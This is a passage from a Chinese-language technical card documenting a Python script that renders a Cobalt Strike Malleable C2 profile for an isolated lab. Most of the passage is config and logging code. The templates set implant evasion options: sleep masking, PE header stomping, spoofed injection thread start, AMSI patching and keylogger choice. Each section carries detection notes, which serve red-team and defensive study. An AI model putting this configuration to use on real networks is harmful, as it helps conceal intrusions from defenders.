检测/噪声：无独立行为，随配置解析触发；校验只在内存中进行，不写注册表、文件或系统配置。

### 3. JSON Lines 日志与 UTC 时间戳

本段实现 D02 第 4 节的 JSON Lines 日志：每条日志一个对象、UTF-8、字段固定、可选字段缺省时不写 `null`，写入 `stderr`；日志级别低于阈值时不输出。时间戳由 `datetime.now(timezone.utc)` 生成 RFC 3339 UTC 毫秒并带 `Z`。

```python
# profile_inject_builder.py 第 3/14 段：JSON Lines 日志与 UTC 时间戳
def utc_now_ms() -> str:
    """返回 RFC 3339 UTC 毫秒时间戳，形如 2026-12-23T08:00:00.123Z。"""
    now = datetime.now(timezone.utc)
    # 毫秒取整并补齐 3 位，避免 0–99 毫秒丢失前导零；时区固定 UTC 并带 Z。
    return now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"


class Logger:
    """D02 JSON Lines 日志写入器；按 log_level 阈值过滤，固定输出到 stderr。"""

    RANK = {"DEBUG": 10, "INFO": 20, "WARN": 30, "ERROR": 40}

    def __init__(self, level: str = DEFAULT_LOG_LEVEL, stream=None) -> None:
        # 级别非法时回退 INFO，避免日志初始化本身抛错掩盖真正的配置错误。
        self.level = level if level in self.RANK else DEFAULT_LOG_LEVEL
        self.stream = stream if stream is not None else sys.stderr
        self._threshold = self.RANK[self.level]

    def set_level(self, level: str) -> None:
        """配置合并后更新阈值；只接受 LOG_LEVELS 内的值，非法值保持 INFO。"""
        if level in self.RANK:
            self.level = level
            self._threshold = self.RANK[level]

    def emit(self, level: str, event: str, rc: int, msg: str, *, err: str | None = None,
             bytes_: int | None = None, duration_ms: int | None = None) -> None:
        """写一条 JSON 日志；level 低于阈值时不输出，可选字段为 None 时省略。"""
        # 级别不在已知集合或低于阈值时直接返回，避免产生非 D02 枚举的日志。
        if level not in self.RANK or self.RANK[level] < self._threshold:
            return
        # msg 压成单行并截断到 256 字符，符合 D02 单行短句约束。
        clean_msg = " ".join(str(msg).splitlines())[:256]
        record = {
            "ts": utc_now_ms(),
            "level": level,
            "component": COMPONENT,
            "event": event,
            "session_id": "",
            "task_id": "",
            "rc": int(rc),
            "msg": clean_msg,
        }
        # 可选字段只在有值时写入，不写 null 占位；err 截断到 300 字符避免单条超 4 KiB。
        if err:
            record["err"] = " ".join(str(err).splitlines())[:300]
        if bytes_ is not None:
            record["bytes"] = int(bytes_)
        if duration_ms is not None:
            record["duration_ms"] = int(duration_ms)
        # 紧凑分隔符保证每行一个完整 JSON 对象；flush 使重定向日志及时落盘便于排障。
        self.stream.write(json.dumps(record, ensure_ascii=False, separators=(",", ":")) + "\n")
        self.stream.flush()
```
条件：Python 3.11+ 标准库；输出只写 `stderr`；调用方负责把 `stderr` 重定向到受控文件并在清理阶段删除。
检测/噪声：日志为脚本自产记录，不是系统遥测；不打印配置原文、令牌、凭据、载荷字节或真实地址。

### 4. JSON 配置读取与错误映射

本段实现 JSON 配置文件读取：检查 1 MiB 上限、UTF-8 BOM、UTF-8 解码、空文件、重复 JSON 键与顶层对象类型，并把文件缺失/权限拒绝/JSON 语法错误分别映射到 D02 的 `E_ARG`/`E_PERM`/`E_JSON`。默认路径不存在时跳过文件层，显式 `--config` 或 `CSKF_CONFIG` 不存在才退出 1。

```python
# profile_inject_builder.py 第 4/14 段：JSON 配置读取与错误映射
def load_json_config(path_text: str, explicit: bool, logger: Logger) -> dict:
    """读取并解析 JSON 配置对象；返回 dict，按 D02 第 3.2 节映射缺失/权限/格式错误。"""
    path = Path(path_text)

    # 先读原始字节：区分默认路径缺失（跳过文件层）与显式指定路径缺失（E_ARG）。
    try:
        raw = path.read_bytes()
    except FileNotFoundError as exc:
        if explicit:
            raise CardError(EXIT_ARG, "E_ARG", f"config file not found: {path}") from exc
        # 默认 ./cskf.json 不存在时记录 WARN 并使用内层/默认值，不视为错误。
        logger.emit("WARN", "config.missing", 0, f"config file not found, using defaults: {path}")
        return {}
    except PermissionError as exc:
        raise CardError(EXIT_PERM, "E_PERM", f"config file access denied: {path}") from exc
    except OSError as exc:
        # 其他读取错误：显式路径按参数错误退出，默认路径跳过文件层并提示。
        if explicit:
            raise CardError(EXIT_ARG, "E_ARG", f"cannot read config file: {path}: {exc.strerror}") from exc
        logger.emit("WARN", "config.missing", 0, f"config unreadable, using defaults: {path}")
        return {}

    # D02 限制配置文件 ≤1 MiB；先看字节长度再解码，避免超大文件占内存。
    if len(raw) > MAX_CONFIG_BYTES:
        raise CardError(EXIT_VERIFY, "E_JSON", f"config file exceeds {MAX_CONFIG_BYTES} bytes")
    # UTF-8 BOM 会影响首个字段名解析，按 D02 归 E_JSON。
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CardError(EXIT_VERIFY, "E_JSON", "config file starts with UTF-8 BOM; save as UTF-8 without BOM")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CardError(EXIT_VERIFY, "E_JSON", f"config is not valid UTF-8: {exc}") from exc
    # 空文件不是合法 JSON 对象，按 E_JSON 处理。
    if not text.strip():
        raise CardError(EXIT_VERIFY, "E_JSON", "config file is empty")

    def reject_duplicates(pairs: list[tuple[str, object]]) -> dict:
        """object_pairs_hook：检测重复键并抛 CardError，避免后者静默覆盖前者。"""
        obj: dict = {}
        for key, value in pairs:
            if key in obj:
                raise CardError(EXIT_VERIFY, "E_JSON", f"duplicate JSON key: {key}")
            obj[key] = value
        return obj

    # JSON 语法错误给出所在行号；重复键的 CardError 原样向上传递，不被 JSONDecodeError 捕获。
    try:
        obj = json.loads(text, object_pairs_hook=reject_duplicates)
    except CardError:
        raise
    except json.JSONDecodeError as exc:
        raise CardError(EXIT_VERIFY, "E_JSON", f"JSON syntax error at line {exc.lineno}: {exc.msg}") from exc
    # 顶层必须是对象，数组/字符串/数字无法按字段名取值。
    if not isinstance(obj, dict):
        raise CardError(EXIT_VERIFY, "E_JSON", "config top level must be a JSON object")
    return obj
```
条件：仅读取本地 UTF-8 JSON 文件；不联网、不写文件；配置大于 1 MiB、带 BOM、重复键、非 UTF-8、空文件或顶层非对象时退出 3（`E_JSON`）。
检测/噪声：读取配置文件不产生系统遥测；`config.missing` 只在默认文件缺失/不可读时输出 `WARN`，不打印配置内容。

### 5. 命令行解析与四层配置合并

本段解析命令行选项并实现 D02 的四层合并 `命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值`。合并时按字段分别做类型检查与逻辑校验：`log_level`、`allocator`、URI、`spawnto_exe` 非法按 `E_ARG`；字段类型不符或环境变量布尔解析失败按 `E_VERIFY`；未知 JSON 字段只记一次 `WARN`。

```python
# profile_inject_builder.py 第 5/14 段：命令行解析与四层配置合并
# 环境变量名固定为 CSKF_ 加大写字段名（D02 第 2 节约定），入口 CSKF_CONFIG 单独处理。
ENV_KEYS = {
    "config_path": "CSKF_CONFIG",
    "log_level": "CSKF_LOG_LEVEL",
    "stager_uri_x86": "CSKF_STAGER_URI_X86",
    "stager_uri_x64": "CSKF_STAGER_URI_X64",
    "spawnto_exe": "CSKF_SPAWNTO_EXE",
    "allocator": "CSKF_ALLOCATOR",
    "sleep_mask": "CSKF_SLEEP_MASK",
}
# JSON 允许的字段名（不含入口 config_path；D02 规定入口不在 JSON 内）。
KNOWN_JSON_FIELDS = {"log_level", "stager_uri_x86", "stager_uri_x64", "spawnto_exe", "allocator", "sleep_mask"}
# 带值命令行选项到 Options 字段的映射；紧凑形式 --x=value 不实现，避免与 D02 示例混淆。
VALUE_FLAGS = {
    "--config": "config_path",
    "--log-level": "log_level",
    "--stager-uri-x86": "stager_uri_x86",
    "--stager-uri-x64": "stager_uri_x64",
    "--spawnto-exe": "spawnto_exe",
    "--allocator": "allocator",
    "--sleep-mask": "sleep_mask",
}
# 无值开关：只设置布尔字段，不接受附加参数。
BOOL_FLAGS = {"--emit-profile": "emit_profile", "--selftest": "selftest", "--help": "help"}


def parse_args(argv: list[str]) -> Options:
    """解析 main 传入的参数列表；返回 Options，未知参数、缺值或多余位置参数抛 E_ARG。"""
    opts = Options()
    i = 1
    while i < len(argv):
        arg = argv[i]
        # 无值开关直接置位并前进一步。
        if arg in BOOL_FLAGS:
            setattr(opts, BOOL_FLAGS[arg], True)
            i += 1
            continue
        # 带值选项必须紧跟一个非 -- 开头的值，否则按缺值报 E_ARG。
        if arg in VALUE_FLAGS:
            if i + 1 >= len(argv) or argv[i + 1].startswith("--"):
                raise CardError(EXIT_ARG, "E_ARG", f"option {arg} requires a value")
            setattr(opts, VALUE_FLAGS[arg], argv[i + 1])
            i += 2
            continue
        # 其余参数（包括位置参数、短选项与未知长选项）一律拒绝。
        raise CardError(EXIT_ARG, "E_ARG", f"unknown argument: {arg}")
    return opts


def resolve_config(opts: Options, logger: Logger) -> ProfileConfig:
    """按优先级合并四层配置并校验；返回 ProfileConfig，失败按 D02 退出码抛 CardError。"""
    # 命令行层只收集显式提供的字段；None 表示未提供。
    cli: dict[str, object] = {}
    for name in ("config_path", "log_level", "stager_uri_x86", "stager_uri_x64", "spawnto_exe", "allocator", "sleep_mask"):
        val = getattr(opts, name)
        if val is not None:
            cli[name] = val
    # 环境变量层：空字符串视为未设置，避免导出空变量覆盖 JSON/默认值。
    env: dict[str, str] = {}
    for name, env_name in ENV_KEYS.items():
        raw_env = os.environ.get(env_name)
        if raw_env:
            env[name] = raw_env

    # 入口路径按 --config > CSKF_CONFIG > 默认值解析；显式来源决定缺失时是否报错。
    if "config_path" in cli:
        config_path = cli["config_path"]
    elif "config_path" in env:
        config_path = env["config_path"]
    else:
        config_path = DEFAULT_CONFIG_FILE
    explicit = ("config_path" in cli) or ("config_path" in env)
    if not isinstance(config_path, str) or not config_path:
        raise CardError(EXIT_ARG, "E_ARG", "config path must be a non-empty string")
    json_obj = load_json_config(config_path, explicit, logger)

    # 未知 JSON 字段只提醒一次，不打印字段值（值可能含本地路径或敏感内容）。
    unknown_fields = sorted(key for key in json_obj if key not in KNOWN_JSON_FIELDS)
    if unknown_fields:
        logger.emit("WARN", "config.unknown_fields", 0, f"unknown JSON field(s) ignored: {','.join(unknown_fields)}")

    def pick(name: str, default):
        """按 命令行 > 环境变量 > JSON > 默认值 返回 (值, 来源)，来源用于区分退出码。"""
        if name in cli:
            return cli[name], "cli"
        if name in env:
            return env[name], "env"
        if name in json_obj:
            return json_obj[name], "json"
        return default, "default"

    def require_str(name: str, value, source: str) -> str:
        """字段类型检查：非字符串（JSON 数字/布尔/数组/对象）按 E_VERIFY 退出。"""
        if not isinstance(value, str):
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"{name} from {source} must be a string, got {type(value).__name__}")
        return value

    # log_level：先校验类型，再校验枚举；枚举非法按 E_ARG。
    raw, src = pick("log_level", DEFAULT_LOG_LEVEL)
    log_level = validate_log_level(require_str("log_level", raw, src))

    # 两个 stager URI：各自校验格式；相同路径只给 WARN，不阻断（c2lint 可接受与否由许可版本决定）。
    raw, src = pick("stager_uri_x86", DEFAULT_STAGER_URI_X86)
    uri_x86 = validate_uri("stager_uri_x86", require_str("stager_uri_x86", raw, src))
    raw, src = pick("stager_uri_x64", DEFAULT_STAGER_URI_X64)
    uri_x64 = validate_uri("stager_uri_x64", require_str("stager_uri_x64", raw, src))
    if uri_x86 == uri_x64:
        logger.emit("WARN", "config.same_stager_uri", 0, "stager_uri_x86 equals stager_uri_x64; verify c2lint accepts a shared staging path")

    # spawnto_exe 与 allocator：都是字符串，逻辑约束由对应校验函数抛 E_ARG。
    raw, src = pick("spawnto_exe", DEFAULT_SPAWNTO_EXE)
    spawnto_exe = validate_spawnto(require_str("spawnto_exe", raw, src))
    raw, src = pick("allocator", DEFAULT_ALLOCATOR)
    allocator = validate_allocator(require_str("allocator", raw, src))

    # sleep_mask：JSON 层必须是原生布尔；命令行/环境变量取字符串字面量，默认值是布尔 True。
    raw, src = pick("sleep_mask", DEFAULT_SLEEP_MASK)
    if src == "json":
        if not isinstance(raw, bool):
            raise CardError(EXIT_VERIFY, "E_VERIFY", "sleep_mask from json must be a boolean")
        sleep_mask = raw
    elif isinstance(raw, bool):
        sleep_mask = raw
    elif isinstance(raw, str):
        parsed = parse_bool_text(raw)
        if parsed is None:
            if src == "cli":
                raise CardError(EXIT_ARG, "E_ARG", f"sleep_mask from cli must be true or false, got {raw!r}")
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"sleep_mask from {src} must be true or false, got {raw!r}")
        sleep_mask = parsed
    else:
        raise CardError(EXIT_VERIFY, "E_VERIFY", f"sleep_mask from {src} must be true or false, got {type(raw).__name__}")

    # 所有字段校验通过后构造最终配置；内部不保留配置路径，避免日志泄漏本地目录。
    return ProfileConfig(
        log_level=log_level,
        stager_uri_x86=uri_x86,
        stager_uri_x64=uri_x64,
        spawnto_exe=spawnto_exe,
        allocator=allocator,
        sleep_mask=sleep_mask,
    )
```
条件：环境变量只在当前进程临时设置（不写入用户级/系统级）；配置文件缺失、权限与格式按 D02 映射；`--sleep-mask` 命令行非法按 `E_ARG`，`CSKF_SLEEP_MASK` 非法按 `E_VERIFY`。
检测/噪声：无网络与文件写入；只读取一次本地 JSON 与当前进程环境变量；日志只含字段名、数量与结果。

### 6. 骨架模板：头部与 `http-stager` 块

本段给出 profile 头部模板与 `http-stager` 块模板。头部只放 `host_stage` 全局选项与来源声明；`http-stager` 含 `uri_x86`/`uri_x64`、`client` 固定请求头与 `server.output` 的 `prepend`/`append`/`print`，不写数据变换语言。模板使用 `string.Template` 的 `$变量`，由第 9 段 `render_profile` 替换。

```python
# profile_inject_builder.py 第 6/14 段：骨架模板：头部与 http-stager 块
# 头部模板：只声明来源与 host_stage；演示 staging 时设为 true，生产建议按公开资料设 false 并使用 stageless。
PROFILE_HEADER_TEMPLATE = """\
# cskf-lab-inject-post.profile
# R-C2X-90 原创块骨架（不是 Cobalt Strike 官方模板，也不复制任何商业 profile）。
# 语法对照公开 Malleable C2 文档与库内 4.9 风格公开 profile（jquery-c2.4.9.profile、MalleableExplained.md）。
# 本文件由 profile_inject_builder.py 渲染生成；仅用于已授权隔离靶场，替换值后再交给 c2lint。
# 未包含 http-get/http-post；与 R-C2X-13 的块合并后再交给 teamserver，c2lint 可能提示使用默认事务。

# 仅隔离靶场演示分阶段下载时启用；公开资料建议生产改用 stageless 并设 host_stage "false"
set host_stage "true";
"""

# http-stager 模板：只使用 prepend/append/print；$stager_uri_x86 与 $stager_uri_x64 由 render_profile 替换。
HTTP_STAGER_TEMPLATE = """\
# ---------------------------------------------------------------------------
# http-stager：分阶段下载的 URI、请求头与响应体包装（仅隔离靶场）
# ---------------------------------------------------------------------------
http-stager {
    # x86 stager 下载路径，必须以 / 开头，不含查询串、片段与连续 //
    set uri_x86 "$stager_uri_x86";
    # x64 stager 下载路径，替换后与 x86 路径按靶场需要保持一致或分开
    set uri_x64 "$stager_uri_x64";

    client {
        # 请求头集合固定；只在自有重定向器或域前置实验时再按官方文档增加 Host 头
        header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
        # Referer 指向本机回环测试页，不写外部站点
        header "Referer" "http://127.0.0.1/";
    }

    server {
        # 响应头与 http-config 来源保持独立，避免与 R-C2X-13 重复定义同名头冲突
        header "Content-Type" "application/octet-stream";
        output {
            # http-stager 不支持 mask/base64/base64url 等数据变换语言
            # 前缀/后缀由 stager 在本地按已知长度剥离，这里只放固定良性字节
            prepend "/*";
            append "*/";
            # 终止语句：把 stage 字节放进 HTTP 响应体
            print;
        }
    }
}
"""
```
条件：仅作为模板使用，不能直接交给 `c2lint` 或 teamserver（含 `$` 模板变量，需经脚本渲染）；`host_stage "true"` 仅用于隔离靶场 staging 演示。
检测/噪声：模板本身不产生流量；渲染后若启用 `host_stage "true"`，网络侧会看到按 `uri_x86`/`uri_x64` 发起的 staging GET 与带固定前后缀的响应，属于配置派生特征而非脚本行为。

### 7. 骨架模板：`stage` 块

本段给出 `stage` 块模板：`sleep_mask` 使用 `$sleep_mask` 模板变量，其余选项取固定骨架值，并在注释中标出 `stage` 自身可选的 `allocator`/`smartinject`/`syscall_method` 以及 `transform` 中 `strrep` 与 `stringw` 的区别。模板只表示结构与键名，不代表任何真实载荷的内存布局。

```python
# profile_inject_builder.py 第 7/14 段：骨架模板：stage 块
# stage 模板：$sleep_mask 由 render_profile 替换为 true/false；其余为固定骨架值。
# 注意：stage 的 transform 支持 prepend/append/strrep；process-inject 的 transform 只支持 prepend/append。
STAGE_TEMPLATE = """\
# ---------------------------------------------------------------------------
# stage：Beacon 反射加载 DLL 在内存中的加载与改写选项（仅隔离靶场）
# ---------------------------------------------------------------------------
stage {
    # 睡眠前对 Beacon 内存做混淆（CS 3.12+）；对应内存加密窗口的扫描观测
    set sleep_mask "$sleep_mask";
    # false 表示最终内存页为 RX；true 使用 RWX，长期 RWX 在扫描中更显眼
    set userwx "false";
    # 反射加载完成后尝试释放初始 rDLL 包占用的内存，减少残留映像
    set cleanup "true";
    # 混淆导入表、覆盖未用头部并在无头内存复制（CS 4.2 起也混淆 .text）
    set obfuscate "true";
    # 加载后抹掉 MZ/PE/e_lfanew，降低内存镜像头特征
    set stomppe "true";
    # 伪造 PE 头编译时间，选用与隔离靶场一致的无害固定值
    set compile_time "01 Jan 2020 00:00:00";
    # 向 DLL 写入一个固定字符串常量（公开 profile 注释为 Add this string to the DLL）
    # 它不是替换语句；替换/删除字符串由下面 transform 块内的 strrep 完成
    stringw "cskf-lab";
    # 二进制改写：prepend/append 构成前后缀，strrep 做字符串替换或删除
    transform-x86 {
        # 在 x86 rDLL 开头追加两个 NOP，仅作块骨架示例，长度与指令语义需自行核对
        prepend "\\x90\\x90";
        # 示例：启用 strrep 会替换或删除匹配字符串，修改后需对照 c2lint 与内存扫描
        # strrep "beacon.dll" "";
    }
    transform-x64 {
        # 在 x64 rDLL 开头追加两个 NOP，仅作块骨架示例
        prepend "\\x90\\x90";
    }
    # 以下为 stage 中本卡未启用的公开选项，按许可版本与 c2lint 核对后再打开：
    # set allocator "VirtualAlloc";        # 选项为 HeapAlloc/MapViewOfFile/VirtualAlloc
    # set smartinject "true";              # 用嵌入函数指针提示启动 Beacon（CS 4.1+）
    # set syscall_method "None";           # CS 4.8+：None/Direct/Indirect
    # set module_x64 "cskflab.dll";        # 模块踩踏目标，选错库会拖垮宿主进程
}
"""
```
条件：仅作为模板使用，含 `$sleep_mask` 模板变量，需经脚本渲染；`stringw` 与 `strrep` 均为配置语法，不含任何真实载荷字节；`prepend "\\x90\\x90"` 在渲染后的 profile 中表示两个 NOP 字节。
检测/噪声：模板本身不产生内存行为；渲染并加载到隔离靶场 Beacon 后，`sleep_mask` 对应睡眠期内存混淆窗口，`obfuscate`/`stomppe`/`compile_time`/`stringw`、`transform` 改变内存镜像特征，属于 `T1620` 相关观测面而非脚本自身行为。

### 8. 骨架模板：`process-inject` 块

本段给出 `process-inject` 块模板：`allocator` 使用 `$allocator` 模板变量，`min_alloc`/`startrwx`/`userwx` 取公开示例的保守值，`transform-x86`/`transform-x64` 只放 `prepend`，`execute` 按公开文档顺序列出自注入优先的候选入口并以清单行指定的 `CreateThread "ntdll.dll!RtlUserThreadStart+0x17"` 开头。该顺序决定实际尝试的技术与可观测事件。

```python
# profile_inject_builder.py 第 8/14 段：骨架模板：process-inject 块
# process-inject 模板：$allocator 由 render_profile 替换；transform 只允许 prepend/append（无 strrep）。
PROCESS_INJECT_TEMPLATE = """\
# ---------------------------------------------------------------------------
# process-inject：注入内容分配、页权限、前后缀与注入入口候选（仅隔离靶场）
# ---------------------------------------------------------------------------
process-inject {
    # 远程内存分配方式：VirtualAllocEx 或 NtMapViewOfSection（后者仅同架构）
    set allocator "$allocator";
    # 注入内容的最小分配大小（字节）；按需调大，公开示例常用 17500
    set min_alloc "17500";
    # 初始页权限：false = RW，true = RWX；与 userwx 一起决定先写后执行的权限切换
    set startrwx "false";
    # 最终页权限：false = RX，true = RWX；避免长期可写可执行页
    set userwx "false";

    # 注入内容前缀填充；process-inject 的 transform 只支持 prepend/append，不支持 strrep
    transform-x86 {
        # 在 x86 注入内容开头追加两个 NOP 作为前后缀骨架
        prepend "\\x90\\x90";
    }
    transform-x64 {
        # 在 x64 注入内容开头追加两个 NOP 作为前后缀骨架
        prepend "\\x90\\x90";
    }

    # 注入入口按书写顺序尝试，不适用或失败则换下一个；顺序会改变可观测事件
    execute {
        # 自注入优先：线程起始地址指向 ntdll!RtlUserThreadStart 附近偏移（偏移随版本核对）
        CreateThread "ntdll.dll!RtlUserThreadStart+0x17";
        # 普通 CreateThread 作为自注入回退，线程起始地址落在调用方代码内
        CreateThread;
        # 挂起子进程的 Early Bird 注入（post-ex 作业）；仅对挂起进程有效
        NtQueueApcThread-s;
        # 跨进程注入：触发 Sysmon 8（CreateRemoteThread）
        CreateRemoteThread;
        # 跨会话/跨架构注入回退：触发 Sysmon 8，x86->x64 时使用 RWX 桩
        RtlCreateUserThread;
        # 其余公开候选按需启用：SetThreadContext（仅挂起进程）、NtQueueApcThread（跨进程）
    }
    # 以下为 process-inject 中本卡未启用的公开选项，按许可版本核对后再打开：
    # set bof_allocator "VirtualAlloc";    # CS 4.7+：VirtualAlloc/MapViewOfFile/HeapAlloc
    # set bof_reuse_memory "true";         # CS 4.7+：BOF 内存复用
}
"""
```
条件：仅作为模板使用，含 `$allocator` 模板变量；`execute` 中的字符串不是可执行地址，而是 profile 对线程起始地址的配置字符串；需经脚本渲染并由授权副本 `c2lint` 校验。
检测/噪声：模板本身不触发注入；渲染并用于隔离靶场后，`allocator`/`min_alloc`/`startrwx`/`userwx` 影响私有可执行内存分配与页权限切换，`execute` 首项使线程起始地址指向 `RtlUserThreadStart` 附近，其余项可能产生 Sysmon 8/10 与 ETW 线程事件，属于 `T1055` 观测面而非脚本自身行为。

### 9. 骨架模板：`post-ex` 块与整体渲染

本段给出 `post-ex` 块模板与 `render_profile`：模板用 `$spawnto_exe` 替换两处目标进程，并在注释中说明 `smartinject`、`thread_hint`、`amsi_disable` 与可选的 CS 4.9 `cleanup`；`render_profile` 用 `string.Template.substitute` 一次性替换五个模板变量、检查 `<...>` 残留并返回完整 profile 文本。

```python
# profile_inject_builder.py 第 9/14 段：骨架模板：post-ex 块与整体渲染
# post-ex 模板：$spawnto_exe 出现两次；smartinject 为无下划线键名，thread_hint 按清单行写法。
POST_EX_TEMPLATE = """\
# ---------------------------------------------------------------------------
# post-ex：后渗透作业的目标进程、DLL 处理与线程起始地址提示（仅隔离靶场）
# ---------------------------------------------------------------------------
post-ex {
    # x86 后渗透作业注入的目标进程；最长 63 字符，须是有 .exe 且可按当前权限启动的进程
    set spawnto_x86 "$spawnto_exe";
    # x64 后渗透作业目标进程；本骨架两处共用一个占位符，实际可按位数分开填写
    set spawnto_x64 "$spawnto_exe";
    # 打乱 post-ex DLL 内容并以更收敛的方式安置到内存（CS 3.14+）
    set obfuscate "true";
    # 在 post-ex DLL 中嵌入 GetProcAddress/LoadLibrary 指针，避免遍历 PEB/kernel32
    # 官方键名是 smartinject（无下划线）；清单行的 smart_inject 不是有效键名
    set smartinject "true";
    # 在 powerpick/execute-assembly/psinject 加载前补丁 AmsiScanBuffer（CS 3.13+）
    # 部分 4.x 版本标注弃用；若 c2lint 报告未知/弃用，注释本行后重跑
    set amsi_disable "true";
    # 键盘记录实现：GetAsyncKeyState（默认）或 SetWindowsHookEx（CS 4.2+）
    set keylogger "GetAsyncKeyState";
    # 多线程 post-ex DLL 的伪装线程起始地址：module!function+0x##（CS 4.2+）
    # 公开 profile 也出现 threadhint 拼写，两处以许可版本 c2lint 为准
    set thread_hint "ntdll.dll!RtlUserThreadStart+0x17";
    # CS 4.9+ 可选：post-ex DLL 加载后清理该 post-ex UDRL 内存（与 stage.cleanup 同名不同块）
    # set cleanup "true";
}
"""


def render_profile(cfg: ProfileConfig) -> str:
    """把五个模板变量替换为配置值并拼成单个 profile 文本；返回 str，不写磁盘。"""
    # 按源码顺序拼接五段模板：头部、http-stager、stage、process-inject、post-ex。
    combined = "\n".join((
        PROFILE_HEADER_TEMPLATE,
        HTTP_STAGER_TEMPLATE,
        STAGE_TEMPLATE,
        PROCESS_INJECT_TEMPLATE,
        POST_EX_TEMPLATE,
    ))
    # 模板变量对应卡头五个占位符；spawnto 先做 profile 字符串转义，避免单个反斜杠破坏语法。
    values = {
        "stager_uri_x86": cfg.stager_uri_x86,
        "stager_uri_x64": cfg.stager_uri_x64,
        "spawnto_exe": escape_profile_string(cfg.spawnto_exe),
        "allocator": cfg.allocator,
        "sleep_mask": "true" if cfg.sleep_mask else "false",
    }
    try:
        # string.Template 遇到未知 $变量或孤立 $ 会抛 KeyError/ValueError，统一归为内部错误。
        text = Template(combined).substitute(values)
    except (KeyError, ValueError) as exc:
        raise CardError(EXIT_INTERNAL, "E_INTERNAL", f"profile template substitution failed: {exc}") from exc
    # 渲染后不应残留任何 <...> 占位符；残留说明模板或替换表遗漏，按校验失败退出。
    leftover = sorted(set(PLACEHOLDER_RE.findall(text)))
    if leftover:
        raise CardError(EXIT_VERIFY, "E_VERIFY", f"unresolved placeholder(s) after render: {','.join(leftover)}")
    # 返回完整 UTF-8 文本；调用方负责按需输出到 stdout 或做后续结构检查。
    return text
```
条件：输入为通过校验的 `ProfileConfig`；`Template.substitute` 只做本地字符串替换，不连接 teamserver、不写磁盘；模板变量缺失或残留占位符按内部/校验错误退出。
检测/噪声：渲染在内存中完成，不产生网络、文件或进程行为；渲染结果中的配置项只有在授权隔离靶场加载后才产生对应的 staging、内存、注入与后渗透观测。

### 10. 轻量词法与记号结构

本段定义 `Token`、`Node`、`Issue` 三个数据类并实现轻量词法分析：识别 `{`/`}`/`;`、双引号字符串（支持 `\"`、`\\`、`\n`、`\r`、`\t`、`\xHH`、`\uHHHH` 转义）、裸词与 `#` 注释；字符串不能跨行，单引号与非法转义报 `ERROR`。该词法只覆盖本卡骨架所需语法，不追求完整实现 Malleable C2 文法。

```python
# profile_inject_builder.py 第 10/14 段：轻量词法与记号结构
@dataclass
class Token:
    """词法记号：kind 取 word/string/lbrace/rbrace/semi，text 为解码后的文本，line 为行号。"""

    kind: str
    text: str
    line: int


@dataclass
class Node:
    """语法节点：stmt 为 '关键字 参数... ;'，block 为 '关键字 { 子项... }'。"""

    kind: str
    keyword: str
    line: int
    args: list[Token] = field(default_factory=list)
    children: list["Node"] = field(default_factory=list)


@dataclass
class Issue:
    """校验问题：level 为 ERROR 或 WARN，line 为 profile 行号，message 为单行说明。"""

    level: str
    line: int
    message: str


def tokenize(text: str) -> tuple[list[Token], list[Issue]]:
    """把 profile 文本切成记号与问题列表；注释 # 到行尾丢弃，不执行任何内容。"""
    tokens: list[Token] = []
    issues: list[Issue] = []
    i, n, line = 0, len(text), 1

    # 逐字符扫描：换行计数、空白跳过、注释丢弃、结构符单独成词，其余按字符串或裸词处理。
    while i < n:
        ch = text[i]
        if ch == "\n":
            line += 1
            i += 1
            continue
        if ch in " \t\r":
            i += 1
            continue
        if ch == "#":
            # 注释到行尾结束，不消费换行，让下一轮循环继续累计行号。
            while i < n and text[i] != "\n":
                i += 1
            continue
        if ch in "{};":
            # 三种结构符各自独立成记号，供语法分析器识别块与语句边界。
            kind = {"{": "lbrace", "}": "rbrace", ";": "semi"}[ch]
            tokens.append(Token(kind, ch, line))
            i += 1
            continue
        if ch == '"':
            # 双引号字符串：记录起始行，解析转义；遇到换行或文件结束仍未闭合则报错。
            start_line = line
            buf: list[str] = []
            i += 1
            closed = False
            while i < n:
                c = text[i]
                if c == "\n":
                    break  # profile 字符串不能跨行，保持 i 指向换行由外层计行
                if c == "\\":
                    if i + 1 >= n:
                        break
                    nxt = text[i + 1]
                    # 基本转义：引号、反斜杠与常见空白控制字符直接映射。
                    if nxt in ('"', "\\"):
                        buf.append(nxt)
                        i += 2
                        continue
                    if nxt in ("n", "r", "t"):
                        buf.append({"n": "\n", "r": "\r", "t": "\t"}[nxt])
                        i += 2
                        continue
                    # 十六进制转义 \xHH 与 \uHHHH：校验位数与十六进制字符。
                    if nxt in ("x", "u"):
                        width = 2 if nxt == "x" else 4
                        digits = text[i + 2:i + 2 + width]
                        if len(digits) == width and all(d in "0123456789abcdefABCDEF" for d in digits):
                            buf.append(chr(int(digits, 16)))
                            i += 2 + width
                            continue
                        issues.append(Issue("ERROR", start_line, f"invalid \\{nxt} escape: expected {width} hex digits"))
                        i += 2
                        continue
                    issues.append(Issue("ERROR", start_line, f"unsupported escape \\{nxt} in string"))
                    i += 2
                    continue
                if c == '"':
                    closed = True
                    i += 1
                    break
                buf.append(c)
                i += 1
            if not closed:
                issues.append(Issue("ERROR", start_line, "unterminated string literal (missing closing double quote or newline in string)"))
            tokens.append(Token("string", "".join(buf), start_line))
            continue
        if ch == "'":
            # 单引号不是 profile 合法字符串写法，记录错误后跳过到下一个单引号或行尾。
            issues.append(Issue("ERROR", line, "single-quoted string is not allowed; profile values use double quotes"))
            i += 1
            while i < n and text[i] not in "'\n":
                i += 1
            if i < n and text[i] == "'":
                i += 1
            tokens.append(Token("string", "", line))
            continue
        # 裸词：读取到空白、结构符、引号、分号或注释符为止（如 set、stage、prepend）。
        start = i
        while i < n and text[i] not in ' \t\r\n{};"#':
            i += 1
        tokens.append(Token("word", text[start:i], line))
    return tokens, issues
```
条件：输入为渲染后的 profile 文本；纯内存操作，不执行 profile、不写文件；仅报告本卡语法范围内的词法错误，完整语法以授权副本 `c2lint` 为准。
检测/噪声：无独立行为，随结构校验（第 11–13 段）触发；不产生系统遥测。

### 11. 轻量块结构解析

本段把记号流解析成 `stmt`/`block` 节点树：语句形式为 `关键字 参数... ;`，块形式为 `关键字 { 子项... }`；报告缺失分号、未闭合块、多余 `}`、字符串开头语句与块前误带参数。解析器只建树，不判断键名与取值，键名语义留给第 12–13 段。

```python
